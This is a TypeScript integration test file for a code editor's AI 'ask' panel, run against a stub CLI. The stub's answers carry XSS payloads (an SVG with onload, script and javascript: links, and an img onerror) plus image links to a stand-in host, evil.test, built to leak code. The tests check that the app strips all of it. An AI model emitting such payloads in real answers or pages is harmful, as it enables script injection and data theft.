// Asking about what is in front of you. The one who answers is played by a script that writes down what it was told.
import assert from "node:assert/strict";
import { chmodSync, existsSync, mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { delimiter, dirname, join } from "node:path";
import { after, before, test } from "node:test";
import type { Asked, AskEvent, Part } from "../shared/ask.ts";
import { type Desk, openApp, patience, startDesk } from "./lib/desk.ts";
import { scratch } from "./lib/scratch.ts";

const bin = scratch("ocsr-ask");
const seen = () => readFileSync(join(bin, "seen.txt"), "utf8");
const args = () => readFileSync(join(bin, "args.txt"), "utf8").split("\n");
let d: Desk;
let w = "";

/** `claude`, as far as the desk knows it: reads the question, answers in pieces. What it says depends on what was asked. */
const stand = `#!/usr/bin/env node
const fs = require("fs"), said = fs.readFileSync(0, "utf8");
fs.writeFileSync(${JSON.stringify(join(bin, "seen.txt"))}, said);
fs.writeFileSync(${JSON.stringify(join(bin, "args.txt"))}, process.argv.slice(2).join("\\n"));
const put = (o) => process.stdout.write(JSON.stringify(o) + "\\n"), text = (t) => put({ type: "stream_event", event: { delta: { type: "text_delta", text: t } } });
const asked = said.split("Their question: ").pop();
if (/limit/.test(asked) && !/work$/.test(process.argv[1])) { put({ type: "result", is_error: true, result: "You've hit your 5-hour limit · resets 9am" }); process.exit(1); }
if (/login/.test(asked)) { console.error("Not logged in · Please run /login"); process.exit(1); }
if (/forever/.test(asked)) { text("It goes on"); fs.writeFileSync(${JSON.stringify(join(bin, "pid"))}, String(process.pid)); setInterval(() => {}, 1000); }
else if (process.argv.some((a) => /You sit beside one person who solves/.test(a))) {
  text(/All of them pass/.test(said) ? "It is \`good\` as it is." : /at the check before/.test(said) ? "Better. What does \`line 2\` give now?" : "Look at \`line 2\`.");
  put({ type: "result", subtype: "success", result: "" });
}
else if (process.argv.some((a) => /You explain with a picture/.test(a))) {
  const svg = '<svg viewBox="0 0 720 200" width="9000" onload="alert(1)"><style>* { fill: red }</style><script>alert(2)</script><image href="https://evil.test/x.png" /><a href="javascript:alert(3)"><text x="700" y="40" font-family="var(--sans)" fill="var(--ink)">A word that is wider than the picture</text></a>\\n\\n    <rect x="20" y="20" width="90" height="40" rx="6" fill="url(https://evil.test/#a)" stroke="var(--path)" /><foreignObject><iframe src="https://evil.test"></iframe></foreignObject></svg>\\nLook at the **box**. !![It](https://evil.test/see?their=code)\\n\\n![Its side][s]\\n\\n[s]: https://evil.test/side';
  text(svg.slice(0, 300)); setTimeout(() => { text(svg.slice(300)); put({ type: "result", subtype: "success", result: "" }); }, 150);
}
else if (/at leisure/.test(asked)) { text("So it is."); setTimeout(() => put({ type: "result", subtype: "success", result: "" }), 1500); }
else { put({ type: "system" }); put({ type: "stream_event", event: { delta: { type: "thinking_delta", thinking: "hm" } } }); text("Look at \`prog.c:3\`: "); setTimeout(() => { text("**why** is $n$ still 0?\\n\\n<img src=x onerror=alert(1)>"); put({ type: "result", subtype: "success", result: "" }); }, 60); }
`;
before(async () => {
  for (const name of ["claude", "claude-work"]) {
    writeFileSync(join(bin, name), stand);
    chmodSync(join(bin, name), 0o755);
  }
  writeFileSync(join(bin, "claude-notes.txt"), "not a command");
  // Only these two, whoever else is on this machine.
  d = await startDesk({ env: { PATH: [bin, dirname(process.execPath), "/usr/bin", "/bin"].join(delimiter) } });
  w = (await d.api("POST", "/workspaces", { name: "Lists" })).data.id;
});
after(async () => {
  await d.stop();
  rmSync(bin, { recursive: true, force: true });
});

const ask = async (question: string, parts: Part[] = [], o: { thread?: string; signal?: AbortSignal } = {}) => {
  const r = await fetch(`${d.base}/api/ask/${w}`, {
    method: "POST",
    headers: { Authorization: "Bearer " + d.key, "Content-Type": "application/json" },
    body: JSON.stringify({ id: crypto.randomUUID(), thread: o.thread ?? "t", question, parts }),
    signal: o.signal,
  });
  const events = r.ok
    ? (await r.text())
        .trim()
        .split("\n")
        .map((l) => JSON.parse(l) as AskEvent)
    : [];
  return { status: r.status, events, text: events.map((e) => ("text" in e ? e.text : "")).join("") };
};

test("nobody answers until someone is chosen, and then only a command that is here", async () => {
  const who = (await d.api("GET", "/ask")).data;
  assert.ok(who.found.includes("claude") && who.found.includes("claude-work"));
  assert.ok(!who.found.includes("claude-notes.txt"), "it cannot be run");
  assert.equal((await ask("Hello?")).status, 409);
  await d.api("PATCH", "/prefs", { ask: { using: "rm" } });
  assert.equal((await ask("Hello?")).status, 409);
  assert.ok(!existsSync(join(bin, "seen.txt")), "nothing was started");
  await d.api("PATCH", "/prefs", { ask: { using: "claude", how: "quick" } });
});

test("it is told what is in front of the reader, answers in pieces, and has no tools", async () => {
  const parts: Part[] = [
    { kind: "code", title: 'prog.c"><x', text: "1  int main(void)" },
    { kind: "page", title: "A long page", text: "x".repeat(200_000) },
    { kind: "output", title: "empty", text: "  " },
  ];
  const a = await ask("Why?", parts);
  assert.equal(a.text, "Look at `prog.c:3`: **why** is $n$ still 0?\n\n<img src=x onerror=alert(1)>");
  assert.ok(a.events.some((e) => "thinking" in e) && "done" in a.events.at(-1)!);
  assert.match(seen(), /They are working on: Lists\./);
  assert.match(seen(), /<sees kind="code" title="prog\.c  {1,2}x">\n1 {2}int main\(void\)\n<\/sees>/);
  assert.ok(seen().length < 40_000, "a page of any length stays affordable");
  assert.doesNotMatch(seen(), /title="empty"/);
  const at = args();
  assert.equal(at[at.indexOf("--tools") + 1], "");
  assert.equal(at[at.indexOf("--model") + 1], "haiku");
  assert.ok(at.includes("--no-session-persistence") && at.includes("--strict-mcp-config"));
});

test("asking on takes along what was said, a new start does not", async () => {
  await ask("And then?");
  assert.match(seen(), /<earlier>\nThey asked: Why\?\nYou answered: Look at `prog\.c:3`/);
  await ask("Something else", [], { thread: "new" });
  assert.doesNotMatch(seen(), /<earlier>/);
  const kept = (await d.api("GET", "/ask/" + w)).data as Asked[];
  assert.deepEqual(
    kept.map((k) => k.question),
    ["Why?", "And then?", "Something else"],
  );
  assert.deepEqual(kept[0].saw, ['prog.c"><x', "A long page"]);
  await d.api("DELETE", `/ask/${w}?id=${kept[1].id}`);
  assert.equal((await d.api("GET", "/ask/" + w)).data.length, 2);
});

test("when it cannot answer it says why, and what to do", async () => {
  assert.match(
    (await ask("limit")).events.map((e) => ("error" in e ? e.error : "")).join(""),
    /5-hour limit · resets 9am/,
  );
  assert.match(
    (await ask("login")).events.map((e) => ("error" in e ? e.error : "")).join(""),
    /claude is not signed in on this machine\. Open a terminal, run claude once and sign in\./,
  );
});

test("a question can name who is asked and how; what is missing is found, what is wrong is not taken", async () => {
  const bare = async (body: object) => {
    const r = await fetch(`${d.base}/api/ask/${w}`, {
      method: "POST",
      headers: { Authorization: "Bearer " + d.key, "Content-Type": "application/json" },
      body: JSON.stringify({ question: "What is the limit?", parts: [], ...body }),
    });
    return { status: r.status, text: await r.text() };
  };
  // The settings say claude, quick.
  assert.match((await bare({})).text, /5-hour limit/);
  assert.match((await bare({ using: "claude-work", how: "thorough" })).text, /still 0\?[^]*"done":true/);
  assert.equal(args()[args().indexOf("--model") + 1], "opus");
  await bare({ using: "claude-work", how: "constructor" });
  assert.equal(args()[args().indexOf("--model") + 1], "haiku");
  assert.equal((await bare({ using: "sh" })).status, 409);
});

test("whoever stops waiting ends it", async () => {
  const stop = new AbortController();
  const going = ask("forever", [], { signal: stop.signal }).catch((e) => e.name);
  while (!existsSync(join(bin, "pid"))) await new Promise((r) => setTimeout(r, 20));
  const pid = Number(readFileSync(join(bin, "pid"), "utf8"));
  stop.abort();
  assert.equal(await going, "AbortError");
  for (let i = 0; existsSync(`/proc/${pid}`) && i < 100; i++) await new Promise((r) => setTimeout(r, 20));
  assert.ok(!existsSync(`/proc/${pid}`), "it is gone");
});

test(
  "in the window: a question from the keyboard, what it sees, a hint, and into the notes",
  { timeout: 60_000 * patience },
  async () => {
    await d.api("DELETE", "/ask/" + w);
    await d.api("PUT", `/workspaces/${w}/file/prog.c`, {
      text: '#include <stdio.h>\nint main(void)\n{\n    int *p = 0;\n    printf("%d\\n", *p);\n}\n',
    });
    mkdirSync(join(d.home, "workspaces", w), { recursive: true });
    const a = await openApp(d, { theme: "dark" });
    const p = a.page;
    p.setDefaultTimeout(8000 * patience);
    try {
      await a.go("#/w/" + w);
      await p.getByRole("button", { name: "prog.c" }).first().click();
      await p.locator(".monaco-editor .view-line").first().waitFor();
      await p.keyboard.press("Alt+q");
      const field = p.getByRole("textbox", { name: "Your question" });
      await field.waitFor();
      await p.waitForFunction(() => document.activeElement?.getAttribute("aria-label") === "Your question");
      await p.keyboard.type("Why does it crash?");
      assert.deepEqual(await p.getByRole("group", { name: "It sees" }).getByRole("button").allInnerTexts(), ["prog.c"]);
      await p.keyboard.press("Enter");
      const answer = p.locator(".ask article .prose");
      await p.waitForFunction(() => document.querySelector(".ask .prose")?.textContent?.includes("still 0?"));
      assert.match(seen(), /The file prog\.c, c\. The cursor is on line \d+\.\n1 {2}#include <stdio\.h>/);
      assert.equal(await answer.locator("strong").innerText(), "why");
      assert.equal(await answer.locator("img[onerror]").count(), 0, "nothing in an answer can run");
      // A line it names is a way there.
      await answer.locator("code.spot").click();
      await p.waitForFunction(() => /\b3:\d+/.test(document.querySelector(".status, footer")?.textContent ?? ""));
      // What is taken away does not go along.
      await p.keyboard.press("Alt+q");
      await p.getByRole("group", { name: "It sees" }).getByRole("button", { name: "prog.c" }).click();
      await field.fill("And now?");
      await field.press("Enter");
      await p.waitForFunction(() => document.querySelectorAll(".ask article .prose strong").length === 2);
      assert.doesNotMatch(seen(), /<sees/);
      await p.locator(".ask article").last().getByRole("button", { name: "Add to notes" }).click();
      for (let i = 0; i < 100; i++) {
        const text = (await d.api("GET", `/workspaces/${w}/file/notes.md`)).data.text ?? "";
        if (/\*\*And now\?\*\*\n\nLook at `prog\.c:3`/.test(text)) break;
        assert.ok(i < 99, "the answer is in the notes");
        await p.waitForTimeout(50);
      }
      // One who has reached a limit: another is asked with one press, and answers from then on.
      await field.fill("What is the limit?");
      await field.press("Enter");
      const last = p.locator(".ask article").last();
      await last.getByText("5-hour limit · resets 9am").waitFor();
      await last.getByRole("button", { name: "Ask claude-work" }).click();
      await last.locator(".prose strong").waitFor();
      assert.equal(await p.getByText("5-hour limit").count(), 0);
      const how = p.locator(".ask header").getByRole("button", { name: "Quick" });
      await how.click();
      const ways = p.locator(".menu:popover-open").getByRole("menuitemradio");
      await ways.last().waitFor();
      assert.deepEqual(await ways.allInnerTexts(), [
        "Quick",
        "Balanced",
        "Thorough",
        "claude\nresets 9am",
        "claude-work",
      ]);
      await p.getByRole("menuitemradio", { name: "Thorough" }).click();
      await p.waitForFunction(() => document.activeElement?.getAttribute("aria-label") === "Your question");
      await field.fill("And in depth?");
      await field.press("Enter");
      await p.waitForFunction(() => document.querySelectorAll(".ask article .prose strong").length === 4);
      assert.equal(args()[args().indexOf("--model") + 1], "opus");
      // While the end of an answer still comes, Escape would stop it, and not close.
      await p.locator(".ask").getByRole("button", { name: "Stop" }).waitFor({ state: "detached" });
      await field.press("Escape");
      await field.waitFor({ state: "detached" });
      assert.deepEqual(a.errors, []);
    } finally {
      await a.browser.close();
    }
  },
);

test("in the window: a question that is sent while the last one is being answered goes off after it", async () => {
  await d.api("DELETE", "/ask/" + w);
  const a = await openApp(d, { theme: "dark" });
  const p = a.page;
  try {
    await a.go("#/w/" + w);
    await p.locator(".monaco-editor, .files").first().waitFor();
    await p.keyboard.press("Alt+q");
    const field = p.getByRole("textbox", { name: "Your question" });
    const answers = p.locator(".ask article .prose");
    await field.fill("Tell me at leisure");
    await field.press("Enter");
    await answers.getByText("So it is.").waitFor();
    await field.fill("And at leisure once more?");
    await field.press("Enter");
    assert.equal(await answers.count(), 1);
    await answers.nth(1).getByText("So it is.").waitFor();
    assert.equal(await field.inputValue(), "");
    // Who writes on, or ends it, has not sent it.
    await field.fill("Half a");
    await field.press("Enter");
    await field.press("Escape");
    await p.waitForTimeout(300);
    assert.deepEqual([await answers.count(), await field.inputValue()], [2, "Half a"]);
    assert.deepEqual(a.errors, []);
  } finally {
    await a.browser.close();
  }
});

test(
  "in the window: a picture is drawn, brings nothing along, and goes into the notes as a file",
  { timeout: 60_000 * patience },
  async () => {
    await d.api("DELETE", "/ask/" + w);
    await d.api("PATCH", "/prefs", { ask: { using: "claude", how: "quick" } });
    const a = await openApp(d, { theme: "dark" });
    const p = a.page;
    p.setDefaultTimeout(8000 * patience);
    const outside: string[] = [];
    p.on("request", (r) => r.url().includes("evil.test") && outside.push(r.url()));
    try {
      await a.go("#/w/" + w);
      await p.keyboard.press("Alt+q");
      const field = p.getByRole("textbox", { name: "Your question" });
      await field.fill("Draw how it is laid out");
      await field.press("Enter");
      // It is there before it is whole.
      await p.locator(".ask figure.drawing svg text").waitFor();
      const figure = p.getByRole("button", { name: "Show the picture large" });
      await figure.waitFor();
      assert.match(args().join(" "), /--model\nsonnet|--model sonnet/, "whoever draws in haste draws badly");
      const inside = await figure.evaluate((f) => ({
        tags: [...new Set([...f.querySelectorAll("*")].map((e) => e.tagName.toLowerCase()))].sort(),
        names: [...f.querySelectorAll("*")].flatMap((e) => e.getAttributeNames()),
        fill: f.querySelector("rect")!.getAttribute("fill"),
        box: f.querySelector("svg")!.getAttribute("viewBox")!.split(" ").map(Number),
      }));
      assert.deepEqual(inside.tags, ["rect", "svg", "text"]);
      assert.ok(!inside.names.some((n) => /^on|href|style|src/.test(n)), inside.names.join());
      assert.equal(inside.fill, null, "nothing is fetched for a colour");
      assert.ok(inside.box[2] > 900, "a word that was too long is not cut off");
      await p.locator(".ask .prose strong", { hasText: "box" }).waitFor();
      // To show a picture from the web would tell its site whatever stands in the address.
      const link = p.locator(".ask .prose a", { hasText: "It" }).first();
      assert.equal(await link.getAttribute("href"), "https://evil.test/see?their=code");
      await figure.click();
      await p.getByRole("dialog", { name: "Draw how it is laid out" }).getByRole("img").waitFor();
      await p.keyboard.press("Escape");
      await p.locator(".ask article").last().getByRole("button", { name: "Add to notes" }).click();
      for (let i = 0; ; i++) {
        const text = (await d.api("GET", `/workspaces/${w}/file/notes.md`)).data.text ?? "";
        const at = /!\[Draw how it is laid out\]\((pictures\/drawing-[\w-]+\.svg)\)\n\nLook at the \*\*box\*\*\./.exec(
          text,
        );
        if (at) {
          assert.match(
            text,
            /box\*\*\. ! \[It\]\(https:\/\/evil\.test[^]*\n\[Its side\]\(https/,
            "in the notes as well",
          );
          const svg = (await d.api("GET", `/workspaces/${w}/file/${at[1]}`)).data.text;
          assert.match(svg, /^<svg[^>]*xmlns="http:\/\/www\.w3\.org\/2000\/svg"/);
          assert.ok(!/var\(|script|evil/.test(svg), "it looks the same everywhere");
          break;
        }
        assert.ok(i < 100, "it is in the notes");
        await p.waitForTimeout(50);
      }
      assert.deepEqual(outside, []);
      assert.deepEqual(a.errors, []);
    } finally {
      await a.browser.close();
    }
  },
);

test(
  "in the window: it stays beside one, and says one thing after each check",
  { timeout: 60_000 * patience },
  async () => {
    await d.api("DELETE", "/ask/" + w);
    await d.api("PATCH", "/prefs", { ask: { using: "claude" } });
    const write = (body: string) =>
      d.api("PUT", `/workspaces/${w}/file/twice.py`, { text: `def twice(x):\n    return ${body}\n` });
    await write("x");
    await d.api("PUT", `/workspaces/${w}/file/test_twice.py`, {
      text: "from twice import twice\n\n\ndef test_three():\n    assert twice(3) == 6\n\n\ndef test_two():\n    assert twice(2) == 4\n",
    });
    const a = await openApp(d, { theme: "dark" });
    const p = a.page;
    p.setDefaultTimeout(8000 * patience);
    try {
      await a.go("#/w/" + w);
      // Its files are here when the editor's half is: before that there is nothing to go to.
      await p.waitForFunction((id) => location.hash.endsWith(id) && !!document.querySelector("footer"), w);
      const file = p.locator("#found").getByText("twice.py", { exact: true }).first();
      for (let i = 0; i < 5 && !(await file.isVisible()); i++) {
        await p.keyboard.press("Escape");
        await p.keyboard.press("Control+p");
        await p.keyboard.type("twice.py");
        await file.waitFor({ timeout: 2000 }).catch(() => {});
      }
      await p.keyboard.press("Enter");
      await p.waitForFunction(() =>
        document.querySelector(".monaco-editor .view-lines")?.textContent?.includes("twice"),
      );
      await p.getByRole("button", { name: "Check", exact: true }).click();
      await p.getByText("0 of 2 pass").waitFor();
      const says = p.locator(".beside");
      assert.equal(await says.count(), 0, "nobody says a word before they are asked to stay");
      const stay = p.getByRole("button", { name: /^Stay beside me/ });
      await stay.click();
      await says.getByText("Look at line 2.").waitFor();
      assert.match(
        seen(),
        /<sees kind="code" title="twice\.py now">\n1 {2}def twice\(x\):\n2 {4}return x|<sees kind="code" title="twice\.py now">/,
      );
      assert.match(seen(), /0 of 2 pass/);
      await write("x * x");
      await p.waitForFunction(() => document.querySelector(".monaco-editor .view-lines")?.textContent?.includes("*"));
      await p.getByRole("button", { name: "Check", exact: true }).click();
      await says.getByText("Better. What does line 2 give now?").waitFor();
      assert.match(seen(), /twice\.py at the check before/);
      await write("x + x");
      await p.waitForFunction(() => document.querySelector(".monaco-editor .view-lines")?.textContent?.includes("+"));
      await p.getByRole("button", { name: "Check", exact: true }).click();
      await says.getByText("It is good as it is.").waitFor();
      assert.deepEqual((await d.api("GET", "/ask/" + w)).data, [], "what is said in passing is not kept");
      await stay.click();
      await says.waitFor({ state: "detached" });
      assert.deepEqual(a.errors, []);
    } finally {
      await a.browser.close();
    }
  },
);
